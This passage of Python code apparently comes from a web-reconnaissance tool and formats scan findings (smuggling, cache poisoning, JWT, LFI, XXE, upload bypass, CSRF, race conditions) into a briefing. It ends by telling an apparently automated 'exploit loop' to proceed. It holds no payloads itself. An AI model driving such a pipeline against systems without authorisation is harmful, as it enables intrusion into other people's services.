                lines.append(f"  [{s.get('severity')}] {s.get('url')} ({s.get('type')}): {s.get('detail')}")
        else:
            lines.append("  No smuggling indicators detected.")

        _h("CACHE POISONING")
        cache = recon.get("cache_poison_issues", [])
        if cache:
            for cp in cache:
                lines.append(f"  [{cp.get('severity')}] {cp.get('url')} via {cp.get('header')}: {cp.get('detail')}")
        else:
            lines.append("  No cache poisoning issues detected.")

        _h("OAUTH / JWT")
        oauth = recon.get("oauth_jwt_issues", [])
        if oauth:
            for o in oauth:
                lines.append(f"  [{o.get('severity')}] {o.get('type')} @ {o.get('url')}: {o.get('detail')}")
        else:
            lines.append("  No OAuth/JWT issues detected.")

        _h("LFI / PATH TRAVERSAL")
        lfi = recon.get("lfi_findings", [])
        if lfi:
            for f in lfi:
                lines.append(f"  [{f.get('severity')}] {f.get('url')} param={f.get('param')}: {f.get('detail')}")
        else:
            lines.append("  No LFI/path traversal confirmed.")

        _h("XXE INJECTION")
        xxe = recon.get("xxe_findings", [])
        if xxe:
            for f in xxe:
                lines.append(f"  [{f.get('severity')}] {f.get('url')}: {f.get('detail')}")
        else:
            lines.append("  No XXE endpoints confirmed.")

        _h("FILE UPLOAD BYPASS")
        uploads = recon.get("upload_findings", [])
        if uploads:
            for f in uploads:
                lines.append(f"  [{f.get('severity')}] {f.get('url')} [{f.get('filename')}]: {f.get('detail')}")
        else:
            lines.append("  No upload bypass confirmed.")

        _h("CSRF / CRLF / CLICKJACKING")
        csrf = recon.get("csrf_crlf_findings", [])
        if csrf:
            for f in csrf:
                lines.append(f"  [{f.get('severity')}] {f.get('type')} @ {f.get('url')}: {f.get('detail')}")
        else:
            lines.append("  No CSRF/CRLF/clickjacking issues detected.")

        _h("RACE CONDITIONS + INFORMATION DISCLOSURE")
        race = recon.get("race_info_findings", [])
        if race:
            for f in race:
                lines.append(f"  [{f.get('severity')}] {f.get('type')} @ {f.get('url')}: {f.get('detail')}")
        else:
            lines.append("  No race conditions or information disclosure detected.")

        lines.append("\n" + "=" * 60)
        lines.append("END OF WEB RECON BRIEFING — proceed with exploit loop")
        lines.append("=" * 60)

        return "\n".join(lines)
